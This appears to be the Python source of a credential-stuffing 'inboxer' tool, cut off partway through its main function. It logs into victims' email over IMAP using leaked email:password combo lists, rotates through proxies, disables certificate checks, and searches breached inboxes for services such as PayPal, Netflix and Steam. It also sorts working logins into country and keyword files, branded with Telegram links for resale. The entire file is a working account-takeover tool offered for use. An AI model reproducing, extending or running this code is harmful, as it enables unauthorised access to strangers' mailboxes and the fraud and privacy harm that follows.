import os
import sys
import re
import time
import imaplib
import ssl
import socket
import struct
import base64
import threading
import queue
import subprocess
from datetime import datetime, timedelta
from email.header import decode_header

socket.setdefaulttimeout(20)

def auto_install():
    for pkg in ["colorama"]:
        try:
            __import__(pkg)
        except ImportError:
            try:
                subprocess.check_call([sys.executable, "-m", "pip", "install", pkg],
                                      stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            except Exception:
                pass

auto_install()

from colorama import init, Fore, Style
init(autoreset=True)

APP_VERSION = "4.2"
DEV = "@WatronsCloud"

C_MAIN = Fore.MAGENTA
C_DIM = Fore.LIGHTBLACK_EX
C_INFO = Fore.CYAN
C_HIT = Fore.GREEN
C_WARN = Fore.YELLOW
C_ERR = Fore.RED
C_WHITE = Fore.WHITE
C_END = Style.RESET_ALL

lock = threading.Lock()
print_lock = threading.Lock()
checked = 0
hits_count = 0
valid_count = 0
bad_count = 0
fail_count = 0
start_time = 0.0
SESSION_DIR = None
BASE_DIR = None

COUNTRY_NAMES = {
    "US": "UNITED STATES", "GB": "UNITED KINGDOM", "CA": "CANADA", "AU": "AUSTRALIA", 
    "DE": "GERMANY", "FR": "FRANCE", "IT": "ITALY", "ES": "SPAIN", "BR": "BRAZIL", 
    "IN": "INDIA", "JP": "JAPAN", "KR": "SOUTH KOREA", "CN": "CHINA", "RU": "RUSSIA", 
    "MX": "MEXICO", "SA": "SAUDI ARABIA", "AE": "UAE", "TR": "TURKEY", "NL": "NETHERLANDS", 
    "SE": "SWEDEN", "NO": "NORWAY", "DK": "DENMARK", "FI": "FINLAND", "PL": "POLAND", 
    "CZ": "CZECHIA", "GR": "GREECE", "PT": "PORTUGAL", "IE": "IRELAND", "CH": "SWITZERLAND", 
    "AT": "AUSTRIA", "BE": "BELGIUM", "IS": "ICELAND", "NZ": "NEW ZEALAND", "SG": "SINGAPORE", 
    "MY": "MALAYSIA", "ID": "INDONESIA", "TH": "THAILAND", "VN": "VIETNAM", "PH": "PHILIPPINES", 
    "PK": "PAKISTAN", "AR": "ARGENTINA", "CL": "CHILE", "CO": "COLOMBIA", "IL": "ISRAEL", 
    "IR": "IRAN", "EG": "EGYPT", "NG": "NIGERIA", "KE": "KENYA", "MA": "MOROCCO", 
    "UNKNOWN": "UNKNOWN"
}

FLAGS = {
    "US": "🇺🇸", "GB": "🇬🇧", "CA": "🇨🇦", "AU": "🇦🇺", "DE": "🇩🇪",
    "FR": "🇫🇷", "IT": "🇮🇹", "ES": "🇪🇸", "BR": "🇧🇷", "IN": "🇮🇳",
    "JP": "🇯🇵", "KR": "🇰🇷", "CN": "🇨🇳", "RU": "🇷🇺", "MX": "🇲🇽",
    "SA": "🇸🇦", "AE": "🇦🇪", "TR": "🇹🇷", "NL": "🇳🇱", "SE": "🇸🇪",
    "NO": "🇳🇴", "DK": "🇩🇰", "FI": "🇫🇮", "PL": "🇵🇱", "CZ": "🇨🇿",
    "GR": "🇬🇷", "PT": "🇵🇹", "IE": "🇮🇪", "CH": "🇨🇭", "AT": "🇦🇹",
    "BE": "🇧🇪", "IS": "🇮🇸", "NZ": "🇳🇿", "SG": "🇸🇬", "MY": "🇲🇾",
    "ID": "🇮🇩", "TH": "🇹🇭", "VN": "🇻🇳", "PH": "🇵🇭", "PK": "🇵🇰",
    "AR": "🇦🇷", "CL": "🇨🇱", "CO": "🇨🇴", "IL": "🇮🇱", "IR": "🇮🇷",
    "EG": "🇪🇬", "NG": "🇳🇬", "KE": "🇰🇪", "MA": "🇲🇦", "UNKNOWN": "🏴"
}

HEADER_LINES = (
    "ULP SEARCHER - https://t.me/UltimateUlpSearchBot\n"
    "TELEGRAM CHANNELS - https://t.me/+G921URFoR4oyNWI0\n"
) * 10

MAX_LINES_PER_FILE = 1000

valid_part_counts = {}
valid_line_counts = {}

def pick_combo_file():
    try:
        import tkinter as tk
        from tkinter import filedialog
        root = tk.Tk()
        root.withdraw()
        root.attributes("-topmost", True)
        path = filedialog.askopenfilename(
            title="Combo dosyasını seç",
            filetypes=[("Text / Combo", "*.txt"), ("Tüm dosyalar", "*.*")]
        )
        root.destroy()
        return path or None
    except Exception as e:
        print(f"  {C_ERR}✘ tkinter hatası: {e}{C_END}")
        return None

def pick_proxy_file():
    try:
        import tkinter as tk
        from tkinter import filedialog, messagebox
        root = tk.Tk()
        root.withdraw()
        root.attributes("-topmost", True)
        use = messagebox.askyesno("Proxy", "Proxy dosyası kullanmak istiyor musun?")
        if not use:
            root.destroy()
            return None
        path = filedialog.askopenfilename(
            title="Proxy dosyasını seç",
            filetypes=[("Text", "*.txt"), ("Tüm dosyalar", "*.*")]
        )
        root.destroy()
        return path or None
    except Exception:
        return None

def session_dir():
    global SESSION_DIR
    if SESSION_DIR is None:
        stamp = datetime.now().strftime("%Y-%m-%d_%H-%M-%S")
        base_name = os.path.splitext(os.path.basename(BASE_DIR or "combo"))[0]
        parent = os.path.dirname(os.path.abspath(BASE_DIR)) if BASE_DIR else "Results"
        if not parent:
            parent = "Results"
        SESSION_DIR = os.path.join(parent, f"Hits_{base_name}_{stamp}")
        os.makedirs(SESSION_DIR, exist_ok=True)
        os.makedirs(os.path.join(SESSION_DIR, "Countries"), exist_ok=True)
        os.makedirs(os.path.join(SESSION_DIR, "Keywords"), exist_ok=True)
        
        for fname in ["hits.txt", "bad.txt", "dead.txt"]:
            with open(os.path.join(SESSION_DIR, fname), "w", encoding="utf-8") as f:
                f.write(HEADER_LINES)
                
    return SESSION_DIR

def save_line(filename, content):
    path = os.path.join(session_dir(), filename)
    with lock:
        with open(path, "a", encoding="utf-8") as f:
            f.write(f"{content}\n")

def save_country(cc, email, pw):
    safe_cc = "UNKNOWN" if cc == "??" else cc
    full_country_name = COUNTRY_NAMES.get(safe_cc, safe_cc)
    flag = FLAGS.get(safe_cc, "🏴")
    today_date = datetime.now().strftime("%d.%m") # Örn: 12.12
    
    with lock:
        # Dosya Adı: GERMANY [🇩🇪] [12.12] @watronsgeteway.txt
        filename = f"{full_country_name} [{flag}] [{today_date}] @watronsgeteway.txt"
        path = os.path.join(session_dir(), "Countries", filename)
        
        # Dosya yoksa en başa linkleri ekle
        if not os.path.exists(path):
            with open(path, "w", encoding="utf-8") as f:
                f.write(HEADER_LINES)
                
        # Hesabı dosyaya ekle
        with open(path, "a", encoding="utf-8") as f:
            f.write(f"{email}:{pw}\n")

def save_valid(email, pw):
    with lock:
        if "valid" not in valid_part_counts:
            valid_part_counts["valid"] = 1
            valid_line_counts["valid"] = 0
        else:
            if valid_line_counts["valid"] >= MAX_LINES_PER_FILE:
                valid_part_counts["valid"] += 1
                valid_line_counts["valid"] = 0
                
        part_num = valid_part_counts["valid"]
        
        # Dosya Adı: MIX FRESH Part 1. @watronsgeteway.txt
        filename = f"MIX FRESH Part {part_num}. @watronsgeteway.txt"
        path = os.path.join(session_dir(), filename)
        
        if not os.path.exists(path):
            with open(path, "w", encoding="utf-8") as f:
                f.write(HEADER_LINES)
                
        with open(path, "a", encoding="utf-8") as f:
            f.write(f"{email}:{pw}\n")
            
        valid_line_counts["valid"] += 1

def save_keyword(kw, content):
    safe = re.sub(r'[<>:"/\\|?*]', '_', kw.strip()) or 'keyword'
    path = os.path.join(session_dir(), "Keywords", f"{safe}.txt")
    with lock:
        if not os.path.exists(path):
            with open(path, "w", encoding="utf-8") as f:
                f.write(HEADER_LINES)
                
        with open(path, "a", encoding="utf-8") as f:
            f.write(f"{content}\n")

def clear():
    os.system("cls" if os.name == "nt" else "clear")

def print_banner():
    clear()
    print(f"{C_MAIN}{Style.BRIGHT}")
    print(r"  ██╗    ██╗ █████╗ ████████╗██████╗  ██████╗ ███╗   ██╗███████╗")
    print(r"  ██║    ██║██╔══██╗╚══██╔══╝██╔══██╗██╔═══██╗████╗  ██║██╔════╝")
    print(r"  ██║ █╗ ██║███████║   ██║   ██████╔╝██║   ██║██╔██╗ ██║███████╗")
    print(r"  ██║███╗██║██╔══██║   ██║   ██╔══██╗██║   ██║██║╚██╗██║╚════██║")
    print(r"  ╚███╔███╔╝██║  ██║   ██║   ██║  ██║╚██████╔╝██║ ╚████║███████║")
    print(r"   ╚══╝╚══╝ ╚═╝  ╚═╝   ╚═╝   ╚═╝  ╚═╝ ╚═════╝ ╚═╝  ╚═══╝╚══════╝")
    print(f"{C_END}{C_DIM}                ─── {C_WHITE}INBOXER{C_DIM} v{APP_VERSION} ───{C_END}")
    print()

def print_footer():
    print(f"{C_MAIN}{'═' * 70}{C_END}")
    print(f"{C_MAIN}  Developer  {C_END}│ {C_WHITE}{DEV}{C_END}  {C_MAIN}│{C_END}  {C_DIM}Paid Version{C_END}")
    print(f"{C_MAIN}{'═' * 70}{C_END}")

def ask(label, default=None):
    suffix = f" {C_DIM}[{default}]{C_END}" if default is not None else ""
    val = input(f"  {C_MAIN}❯{C_END} {C_WHITE}{label}{C_END}{suffix} {C_DIM}:{C_END} ").strip()
    return val if val else default

PROVIDER_COUNTRY = {
    "gmail.com": "US", "googlemail.com": "US", "yahoo.com": "US", "ymail.com": "US",
    "outlook.com": "US", "hotmail.com": "US", "live.com": "US", "msn.com": "US",
    "aol.com": "US", "icloud.com": "US", "me.com": "US", "mac.com": "US",
    "gmx.com": "US", "gmx.net": "DE", "gmx.de": "DE", "web.de": "DE", "t-online.de": "DE",
    "freenet.de": "DE", "1und1.de": "DE", "mail.com": "US", "zoho.com": "US",
    "yandex.com": "RU", "yandex.ru": "RU", "blueyonder.co.uk": "GB", "ntlworld.com": "GB",
    "virginmedia.com": "GB", "btinternet.com": "GB", "sky.com": "GB", "talktalk.net": "GB",
    "orange.fr": "FR", "free.fr": "FR", "laposte.net": "FR", "libero.it": "IT",
    "seznam.cz": "CZ", "wp.pl": "PL", "o2.pl": "PL", "interia.pl": "PL",
    "rambler.ru": "RU", "mail.ru": "RU", "naver.com": "KR", "qq.com": "CN",
    "comcast.net": "US", "verizon.net": "US", "att.net": "US", "cox.net": "US",
    "sbcglobal.net": "US", "bellsouth.net": "US", "charter.net": "US", "shaw.ca": "CA",
    "rogers.com": "CA", "telus.net": "CA", "bigpond.com": "AU", "optusnet.com.au": "AU",
    "xtra.co.nz": "NZ", "web.de": "DE", "posteo.de": "DE", "mailbox.org": "DE",
    "windstream.net": "US",
}

TLD_COUNTRY = {
    "uk": "GB", "de": "DE", "fr": "FR", "it": "IT", "es": "ES", "nl": "NL",
    "be": "BE", "ch": "CH", "at": "AT", "se": "SE", "no": "NO", "dk": "DK",
    "fi": "FI", "ie": "IE", "pt": "PT", "pl": "PL", "cz": "CZ", "sk": "SK",
    "hu": "HU", "ro": "RO", "bg": "BG", "gr": "GR", "tr": "TR", "ru": "RU",
    "ua": "UA", "us": "US", "ca": "CA", "au": "AU", "nz": "NZ", "za": "ZA",
    "in": "IN", "pk": "PK", "bd": "BD", "jp": "JP", "kr": "KR", "cn": "CN",
    "tw": "TW", "hk": "HK", "sg": "SG", "my": "MY", "th": "TH", "vn": "VN",
    "ph": "PH", "id": "ID", "br": "BR", "mx": "MX", "ar": "AR", "cl": "CL",
    "co": "CO", "il": "IL", "ir": "IR", "sa": "SA", "ae": "AE", "eg": "EG",
    "ng": "NG", "ke": "KE", "ma": "MA",
}

def country_for(email):
    if "@" not in email:
        return "??"
    domain = email.split("@", 1)[1].lower()
    if domain in PROVIDER_COUNTRY:
        return PROVIDER_COUNTRY[domain]
    tld = domain.rsplit(".", 1)[-1]
    return TLD_COUNTRY.get(tld, tld.upper() if len(tld) == 2 else "??")

IMAP_SERVERS = {
    "outlook.com": "outlook.office365.com", "hotmail.com": "outlook.office365.com",
    "live.com": "outlook.office365.com", "msn.com": "outlook.office365.com",
    "hotmail.co.uk": "outlook.office365.com", "hotmail.fr": "outlook.office365.com",
    "hotmail.de": "outlook.office365.com", "hotmail.it": "outlook.office365.com",
    "hotmail.es": "outlook.office365.com", "outlook.jp": "outlook.office365.com",
    "outlook.sa": "outlook.office365.com", "outlook.fr": "outlook.office365.com",
    "gmail.com": "imap.gmail.com", "googlemail.com": "imap.gmail.com",
    "yahoo.com": "imap.mail.yahoo.com", "ymail.com": "imap.mail.yahoo.com",
    "yahoo.co.uk": "imap.mail.yahoo.com", "yahoo.fr": "imap.mail.yahoo.com",
    "yahoo.de": "imap.mail.yahoo.com", "yahoo.it": "imap.mail.yahoo.com",
    "yahoo.es": "imap.mail.yahoo.com", "yahoo.ca": "imap.mail.yahoo.com",
    "yahoo.com.br": "imap.mail.yahoo.com", "yahoo.com.mx": "imap.mail.yahoo.com",
    "yahoo.co.jp": "imap.mail.yahoo.co.jp", "yahoo.co.in": "imap.mail.yahoo.com",
    "yahoo.com.au": "imap.mail.yahoo.com", "yahoo.com.ar": "imap.mail.yahoo.com",
    "aol.com": "imap.aol.com", "aim.com": "imap.aol.com",
    "icloud.com": "imap.mail.me.com", "me.com": "imap.mail.me.com", "mac.com": "imap.mail.me.com",
    "gmx.com": "imap.gmx.com", "gmx.net": "imap.gmx.net", "gmx.de": "imap.gmx.net",
    "gmx.at": "imap.gmx.net", "gmx.ch": "imap.gmx.net", "gmx.us": "imap.gmx.com",
    "web.de": "imap.web.de",
    "t-online.de": "secureimap.t-online.de", "t-online.com": "secureimap.t-online.de",
    "freenet.de": "mx.freenet.de",
    "1und1.de": "imap.1und1.de", "online.de": "imap.1und1.de",
    "ionos.com": "imap.ionos.com", "ionos.de": "imap.ionos.de",
    "1and1.com": "imap.1and1.com", "1and1.fr": "imap.1and1.fr",
    "mail.com": "imap.mail.com", "email.com": "imap.mail.com",
    "usa.com": "imap.mail.com", "post.com": "imap.mail.com",
    "zoho.com": "imap.zoho.com", "zohomail.com": "imap.zoho.com",
    "zoho.eu": "imap.zoho.eu", "zoho.in": "imap.zoho.in",
    "yandex.com": "imap.yandex.com", "yandex.ru": "imap.yandex.com",
    "yandex.ua": "imap.yandex.com", "yandex.by": "imap.yandex.com",
    "ya.ru": "imap.yandex.com",
    "mail.ru": "imap.mail.ru", "internet.ru": "imap.mail.ru", "bk.ru": "imap.mail.ru",
    "list.ru": "imap.mail.ru", "inbox.ru": "imap.mail.ru",
    "rambler.ru": "imap.rambler.ru", "lenta.ru": "imap.rambler.ru",
    "ro.ru": "imap.rambler.ru", "autorambler.ru": "imap.rambler.ru",
    "protonmail.com": "127.0.0.1", "proton.me": "127.0.0.1", "pm.me": "127.0.0.1",
    "comcast.net": "imap.comcast.net", "xfinity.com": "imap.comcast.net",
    "verizon.net": "incoming.verizon.net",
    "att.net": "imap.mail.att.net", "sbcglobal.net": "imap.mail.att.net",
    "bellsouth.net": "imap.mail.att.net", "ameritech.net": "imap.mail.att.net",
    "pacbell.net": "imap.mail.att.net", "prodigy.net": "imap.mail.att.net",
    "flash.net": "imap.mail.att.net", "nvbell.net": "imap.mail.att.net",
    "swbell.net": "imap.mail.att.net", "wans.net": "imap.mail.att.net",
    "cox.net": "imap.cox.net",
    "charter.net": "mobile.charter.net",
    "shaw.ca": "imap.shaw.ca",
    "rogers.com": "imap.rogers.com",
    "telus.net": "imap.telus.net",
    "bigpond.com": "imap.telstra.com", "bigpond.net.au": "imap.telstra.com",
    "telstra.com": "imap.telstra.com", "telstra.com.au": "imap.telstra.com",
    "optusnet.com.au": "mail.optusnet.com.au",
    "xtra.co.nz": "imap.xtra.co.nz",
    "blueyonder.co.uk": "imap.virginmedia.com",
    "ntlworld.com": "imap.virginmedia.com",
    "virginmedia.com": "imap.virginmedia.com",
    "virgin.net": "imap.virginmedia.com",
    "btinternet.com": "mail.btinternet.com",
    "sky.com": "imap.tools.sky.com",
    "talktalk.net": "imap.talktalk.net",
    "tiscali.co.uk": "imap.tiscali.co.uk",
    "lineone.net": "imap.tiscali.co.uk",
    "orange.fr": "imap.orange.fr", "wanadoo.fr": "imap.orange.fr",
    "free.fr": "imap.free.fr", "laposte.net": "imap.laposte.net",
    "sfr.fr": "imap.sfr.fr", "neuf.fr": "imap.sfr.fr",
    "bbox.fr": "imap.bbox.fr", "aliceadsl.fr": "imap.aliceadsl.fr",
    "libero.it": "imap.libero.it", "virgilio.it": "imap.virgilio.it",
    "tin.it": "imap.tin.it", "alice.it": "imap.alice.it",
    "terra.es": "imap.terra.es", "telefonica.net": "imap.telefonica.net",
    "seznam.cz": "imap.seznam.cz", "email.cz": "imap.seznam.cz",
    "post.cz": "imap.seznam.cz", "spolu.cz": "imap.seznam.cz",
    "wp.pl": "imap.wp.pl", "o2.pl": "imap.o2.pl", "interia.pl": "imap.interia.pl",
    "onet.pl": "imap.onet.pl", "gazeta.pl": "imap.gazeta.pl",
    "ziggo.nl": "imap.ziggo.nl", "kpnmail.nl": "imap.kpnmail.nl",
    "planet.nl": "imap.planet.nl", "xs4all.nl": "imap.xs4all.nl",
    "telenet.be": "imap.telenet.be", "skynet.be": "imap.skynet.be",
    "proximus.be": "imap.proximus.be",
    "bluewin.ch": "imap.bluewin.ch", "sunrise.ch": "imap.sunrise.ch",
    "a1.net": "imap.a1.net", "chello.at": "imap.chello.at",
    "sapo.pt": "imap.sapo.pt", "clix.pt": "imap.clix.pt",
    "uol.com.br": "imap.uol.com.br", "bol.com.br": "imap.bol.com.br",
    "terra.com.br": "imap.terra.com.br", "ig.com.br": "imap.ig.com.br",
    "prodigy.net.mx": "imap.prodigy.net.mx",
    "mweb.co.za": "imap.mweb.co.za", "telkomsa.net": "imap.telkomsa.net",
    "rediffmail.com": "imap.rediffmail.com", "sify.com": "imap.sify.com",
    "nifty.com": "imap.nifty.com", "biglobe.ne.jp": "imap.biglobe.ne.jp",
    "ocn.ne.jp": "imap.ocn.ne.jp",
    "naver.com": "imap.naver.com", "daum.net": "imap.daum.net",
    "hanmail.net": "imap.hanmail.net",
    "qq.com": "imap.qq.com", "163.com": "imap.163.com",
    "126.com": "imap.126.com", "sina.com": "imap.sina.com",
    "sohu.com": "imap.sohu.com",
    "windstream.net": "imap.windstream.net",
}

def guess_host(email):
    if "@" not in email:
        return None
    domain = email.split("@", 1)[1].lower()
    return IMAP_SERVERS.get(domain, "imap." + domain)

def is_microsoft(email):
    lower = email.lower()
    return any(x in lower for x in ("@hotmail.", "@outlook.", "@live.", "@msn."))

def parse_proxy(p):
    p = p.strip()
    if not p:
        return None
    scheme = "http"
    if "://" in p:
        scheme, p = p.split("://", 1)
        scheme = scheme.lower()
    if "@" in p:
        auth, hp = p.split("@", 1)
        user, pw = (auth.split(":", 1) + [None])[:2]
        host, port = hp.rsplit(":", 1)
        if port.isdigit():
            return {"scheme": scheme, "host": host, "port": int(port), "user": user, "pass": pw}
    parts = p.split(":")
    if len(parts) == 2 and parts[1].isdigit():
        return {"scheme": scheme, "host": parts[0], "port": int(parts[1]), "user": None, "pass": None}
    if len(parts) == 4 and parts[3].isdigit():
        return {"scheme": scheme, "host": parts[2], "port": int(parts[3]), "user": parts[0], "pass": parts[1]}
    return None

def recv_exact(sock, n):
    buf = b""
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            raise Exception("short read")
        buf += chunk
    return buf

def socks5_connect(proxy, host, port, timeout=20):
    s = socket.create_connection((proxy["host"], proxy["port"]), timeout=timeout)
    s.settimeout(timeout)
    s.sendall(b"\x05\x02\x00\x02" if proxy["user"] else b"\x05\x01\x00")
    resp = recv_exact(s, 2)
    if resp[0] != 5:
        raise Exception("not socks5")
    if resp[1] == 2:
        u = proxy["user"].encode()
        p = (proxy["pass"] or "").encode()
        s.sendall(b"\x01" + bytes([len(u)]) + u + bytes([len(p)]) + p)
        if recv_exact(s, 2)[1] != 0:
            raise Exception("socks5 auth failed")
    elif resp[1] != 0:
        raise Exception("socks5 no acceptable method")
    hb = host.encode()
    s.sendall(b"\x05\x01\x00\x03" + bytes([len(hb)]) + hb + struct.pack(">H", port))
    r = recv_exact(s, 4)
    if r[1] != 0:
        raise Exception(f"socks5 connect failed {r[1]}")
    atyp = r[3]
    if atyp == 1:
        recv_exact(s, 4)
    elif atyp == 3:
        recv_exact(s, recv_exact(s, 1)[0])
    elif atyp == 4:
        recv_exact(s, 16)
    recv_exact(s, 2)
    return s

def http_connect(proxy, host, port, timeout=20):
    s = socket.create_connection((proxy["host"], proxy["port"]), timeout=timeout)
    s.settimeout(timeout)
    req = f"CONNECT {host}:{port} HTTP/1.1\r\nHost: {host}:{port}\r\n"
    if proxy["user"]:
        cred = base64.b64encode(f"{proxy['user']}:{proxy['pass'] or ''}".encode()).decode()
        req += f"Proxy-Authorization: Basic {cred}\r\n"
    req += "\r\n"
    s.sendall(req.encode())
    buf = b""
    while b"\r\n\r\n" not in buf:
        chunk = s.recv(4096)
        if not chunk:
            raise Exception("proxy closed")
        buf += chunk
    if b" 200 " not in buf.split(b"\r\n", 1)[0]:
        raise Exception("proxy refused CONNECT")
    return s

def open_tunnel(proxy, host, port, timeout=20):
    if proxy["scheme"] in ("socks5", "socks"):
        return socks5_connect(proxy, host, port, timeout=timeout)
    return http_connect(proxy, host, port, timeout=timeout)

class TunneledIMAP4(imaplib.IMAP4):
    def __init__(self, host, port, tunnel_sock):
        self._tunnel_sock = tunnel_sock
        super().__init__(host, port, timeout=20)

    def _create_socket(self, timeout=20):
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        return ctx.wrap_socket(self._tunnel_sock, server_hostname=self.host)

class DirectIMAP4(imaplib.IMAP4_SSL):
    def __init__(self, host, port=993):
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        super().__init__(host, port, ssl_context=ctx, timeout=20)

def get_last_subject(imap, uid):
    try:
        typ, data = imap.fetch(uid, '(BODY.PEEK[HEADER.FIELDS (SUBJECT)])')
        if typ == 'OK' and data and data[0]:
            raw = data[0][1] if isinstance(data[0], tuple) else b''
            txt = raw.decode('utf-8', errors='ignore')
            m = re.search(r'Subject:\s*(.*)', txt, re.I)
            if m:
                subj = m.group(1).strip()
                parts = decode_header(subj)
                out = ''
                for p, enc in parts:
                    if isinstance(p, bytes):
                        out += p.decode(enc or 'utf-8', errors='ignore')
                    else:
                        out += p
                return out[:60].strip()
    except Exception:
        pass
    return None

def do_search(imap, keywords):
    since_date = (datetime.now() - timedelta(days=180)).strftime("%d-%b-%Y")
    start = time.time()
    per_kw = {}
    last_uid = None
    last_subject = None

    for kw in keywords:
        if time.time() - start > 15:
            break
        uids = set()
        for field in ("SUBJECT", "FROM"):
            if time.time() - start > 15:
                break
            try:
                typ, data = imap.search(None, 'SINCE', since_date, field, f'"{kw}"')
                if typ == "OK" and data and data[0]:
                    uids.update(data[0].split())
            except Exception:
                pass
        if uids:
            per_kw[kw] = uids
            try:
                kw_last = max(uids, key=lambda x: int(x))
                if last_uid is None or int(kw_last) > int(last_uid):
                    last_uid = kw_last
            except Exception:
                pass

    if not per_kw:
        return None

    if last_uid:
        last_subject = get_last_subject(imap, last_uid)

    all_uids = set()
    for s in per_kw.values():
        all_uids |= s
    return ([(kw, len(uids)) for kw, uids in per_kw.items()], len(all_uids), last_subject)

def is_auth_error(s):
    upper = s.upper()
    return any(x in upper for x in (
        "AUTHENTICATIONFAILED", "AUTHENTICATION FAILED", "LOGIN",
        "INVALID", "DENIED", "AUTH FAILED", "CREDENTIALS", "PASSWORD", "AUTHENTICATE",
        "BASIC AUTHENTICATION IS DISABLED"
    ))

def check_combo(combo, proxies, keywords):
    try:
        email, pw = combo.split(":", 1)
    except ValueError:
        return ("bad", combo, "bad format")
    if "@" not in email:
        return ("bad", combo, "bad format")
    if is_microsoft(email):
        return ("fail", combo, "microsoft needs oauth")
    host = guess_host(email)
    if not host or host == "127.0.0.1":
        return ("fail", combo, "provider no imap")
    last_err = None
    if not proxies:
        imap = None
        try:
            imap = DirectIMAP4(host, 993)
            imap.login(email, pw)
            imap.select("INBOX", readonly=True)
            found = do_search(imap, keywords)
            try:
                imap.logout()
            except Exception:
                pass
            return ("hit", combo, found) if found else ("valid", combo, None)
        except imaplib.IMAP4.error as e:
            if is_auth_error(str(e)):
                return ("bad", combo, str(e))
            last_err = str(e)
        except socket.timeout:
            return ("fail", combo, "timeout")
        except Exception as e:
            last_err = str(e)
        finally:
            if imap:
                try:
                    imap.shutdown()
                except Exception:
                    pass
        return ("fail", combo, last_err)
    for proxy in proxies:
        imap = None
        try:
            raw = open_tunnel(proxy, host, 993, timeout=20)
            imap = TunneledIMAP4(host, 993, raw)
            imap.login(email, pw)
            imap.select("INBOX", readonly=True)
            found = do_search(imap, keywords)
            try:
                imap.logout()
            except Exception:
                pass
            return ("hit", combo, found) if found else ("valid", combo, None)
        except imaplib.IMAP4.error as e:
            if is_auth_error(str(e)):
                return ("bad", combo, str(e))
            last_err = str(e)
        except socket.timeout:
            return ("fail", combo, "timeout")
        except Exception as e:
            last_err = str(e)
        finally:
            if imap:
                try:
                    imap.shutdown()
                except Exception:
                    pass
    return ("fail", combo, last_err)

def worker(q, proxies, keywords):
    global checked, hits_count, valid_count, bad_count, fail_count
    while True:
        try:
            combo = q.get_nowait()
        except queue.Empty:
            return
        try:
            status, c, data = check_combo(combo, proxies, keywords)
        except Exception as e:
            status, c, data = ("fail", combo, f"uncaught: {e}")

        with print_lock:
            checked += 1
            if status == "hit":
                hits_count += 1
                email, pw = c.split(":", 1)
                per_kw, total, last_subject = data
                cc = country_for(email)
                flag = FLAGS.get(cc, "🏴")
                kw_str = f"{C_DIM}  •  {C_END}".join(
                    f"{C_DIM}{kw}{C_END} {C_MAIN}[{cnt}]{C_END}" for kw, cnt in per_kw
                )
                line = (f"  {C_HIT}✔{C_END} {C_WHITE}{Style.BRIGHT}{email}{C_END}  "
                        f"{C_DIM}┃{C_END} {flag} {C_INFO}{cc}{C_END}  "
                        f"{C_DIM}┃{C_END} {kw_str}")
                print(f"{line}")
                if last_subject:
                    print(f"       {C_DIM}↳ {C_INFO}{last_subject}{C_END}")
                
                print(f"       {C_DIM}· {email}:{pw}{C_END}")

                subj_safe = last_subject.replace("|", "/") if last_subject else ""
                save_line("hits.txt",
                          f"{email}:{pw} | Country: {cc} | Keyword: {', '.join(kw for kw, _ in per_kw)} | Messages: {total} | Subject: {subj_safe}")
                save_country(cc, email, pw)
                for kw, cnt in per_kw:
                    save_keyword(kw, f"{email}:{pw} | Country: {cc} | {kw}: {cnt} | Subject: {subj_safe}")
            elif status == "valid":
                valid_count += 1
                email, pw = c.split(":", 1)
                cc = country_for(email)
                flag = FLAGS.get(cc, "🏴")
                line = (f"  {C_HIT}✔{C_END} {C_WHITE}{email}{C_END}  "
                        f"{C_DIM}┃{C_END} {flag} {C_INFO}{cc}{C_END}  "
                        f"{C_DIM}┃{C_END} {C_DIM}no keyword{C_END}")
                print(f"{line}  {C_DIM}· {email}:{pw}{C_END}")
                save_line("valid.txt", f"{email}:{pw} | Country: {cc}")
                save_valid(email, pw)
            elif status == "bad":
                bad_count += 1
                email = c.split(":", 1)[0] if ":" in c else c
                line = (f"  {C_ERR}✘{C_END} {C_ERR}{email}{C_END}  "
                        f"{C_DIM}┃ invalid{C_END}")
                print(f"{line}  {C_DIM}· {c}{C_END}")
                save_line("bad.txt", c)
            elif status == "fail":
                fail_count += 1
                email = c.split(":", 1)[0] if ":" in c else c
                line = (f"  {C_WARN}◇{C_END} {C_WARN}{email}{C_END}  "
                        f"{C_DIM}┃ fail{C_END}")
                print(f"{line}  {C_DIM}· {c}{C_END}")
                save_line("dead.txt", f"{c} | {data}")

def progress_thread():
    while True:
        time.sleep(2)
        if start_time == 0:
            continue
        elapsed = time.time() - start_time
        rate = checked / elapsed if elapsed > 0 else 0
        bar = f"{C_MAIN}[{C_END}{C_HIT}H:{hits_count}{C_END} {C_WARN}V:{valid_count}{C_END} {C_ERR}B:{bad_count}{C_END} {C_DIM}F:{fail_count}{C_END}{C_MAIN}]{C_END}"
        with print_lock:
            print(f"{C_DIM} ─ {bar} {C_INFO}chk:{checked}{C_END} {C_DIM}{rate:.1f}/s ─{C_END}")

def load_lines(path):
    if not path or not os.path.isfile(path):
        return []
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        return [l.strip() for l in f if l.strip()]

def parse_keywords(raw):
    if not raw:
        return None
    parts = re.split(r'[,|;]+', raw)
    kws = [p.strip() for p in parts if p.strip()]
    return kws[:10] if kws else None

def ensure_kw_file():
    p = "keywords.txt"
    if not os.path.exists(p):
        with open(p, "w", encoding="utf-8") as f:
            f.write("netflix\npaypal\nroblox\nsteam\nspotify\ndiscord\namazon\ndisney")
    return p

def load_kw_file():
    p = ensure_kw_file()
    try:
        with open(p, "r", encoding="utf-8") as f:
            kws = [ln.strip() for ln in f if ln.strip() and not ln.strip().startswith("#")]
        return kws if kws else ["netflix", "paypal", "roblox"]
    except Exception:
        return ["netflix", "paypal", "roblox"]

def main():
    global start_time, BASE_DIR
    print_banner()
    print_footer()
    print()

    file_kws = load_kw_file()
    session_dir()

    print(f"  {C_DIM}📁 session {C_END}{C_INFO}{session_dir()}{C_END}")
    print(f"  {C_DIM}📋 file kw {C_END}{C_MAIN}{len(file_kws)}{C_END}")
    print()

    print(f"  {C_INFO}📂 Combo dosyası seçmek için pencere açılıyor...{C_END}")
    combo_path = pick_combo_file()
    if not combo_path or not os.path.exists(combo_path):
        print(f"  {C_ERR}✘ dosya seçilmedi veya bulunamadı{C_END}")
        time.sleep(2)
        return

    BASE_DIR = combo_path
    global SESSION_DIR
    SESSION_DIR = None
    session_dir()

    print(f"  {C_HIT}✔ combo: {C_END}{C_INFO}{combo_path}{C_END}")
    print(f"  {C_DIM}📁 hits → {C_INFO}{session_dir()}{C_END}")
    print()

    print(f"  {C_INFO}📂 Proxy dosyası sormak için pencere açılıyor...{C_END}")
    proxy_path = pick_proxy_file()

    try:
        threads = int(ask("threads", "10") or "10")
        threads = max(1, threads)
    except ValueError:
